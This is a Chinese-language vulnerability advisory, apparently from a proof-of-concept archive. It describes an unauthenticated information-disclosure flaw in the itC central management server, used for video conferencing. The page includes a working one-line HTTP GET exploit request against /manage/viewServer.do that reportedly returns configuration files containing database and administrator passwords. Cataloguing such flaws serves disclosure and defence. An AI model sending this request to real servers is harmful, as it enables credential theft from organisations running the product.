---
title: itC 中心管理服务器 /manage/viewServer.do 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: ''
product: itC中心管理服务器
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/QZFY4F99gGmsoFYeX52PjsJZ2oS_MDR6qDhZCl6WIa54I7nxnAvr0QGKral1MSVAVx_4IV0I3ezqHdFoQQDKGxwcH872-nU27-mUNHEI7aLwZA1uLE3LNOyHSm1U
references:
- https://www.ddpoc.com/DVB-2026-10957.html
- https://www.hacktwohub.com/4953.html
- https://avd.aliyun.com/detail?id=AVD-2025-1773406
- https://www.ddpoc.com/DVB-2025-10206.html
- https://www.gm7.org/archives/58036
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-41827
---

# itC 中心管理服务器 /manage/viewServer.do 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QZFY4F99gGmsoFYeX52PjsJZ2oS_MDR6qDhZCl6WIa54I7nxnAvr0QGKral1MSVAVx_4IV0I3ezqHdFoQQDKGxwcH872-nU27-mUNHEI7aLwZA1uLE3LNOyHSm1U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：itC中心管理服务器
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

itC中心管理服务器是一款用于视频会议系统的集中管理平台，提供设备管理、用户管理、会议管理等功能，广泛应用于政府、企业、教育等行业的视频会议系统中。itC中心管理服务器 /manage/viewServer.do 接口存在信息泄露漏洞，未授权访问者可通过该接口获取系统配置文件，泄露数据库密码、管理员密码等敏感信息。

## PoC

```http
GET /manage/viewServer.do?type=4 HTTP/1.1
```

独立文件：[`pocs/2026/2026_itc-中心管理服务器-manage-viewserver-do-信息泄露漏洞.http`](../../pocs/2026/2026_itc-中心管理服务器-manage-viewserver-do-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2026-10957.html
- https://www.hacktwohub.com/4953.html
- https://avd.aliyun.com/detail?id=AVD-2025-1773406
- https://www.ddpoc.com/DVB-2025-10206.html
- https://www.gm7.org/archives/58036
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-41827
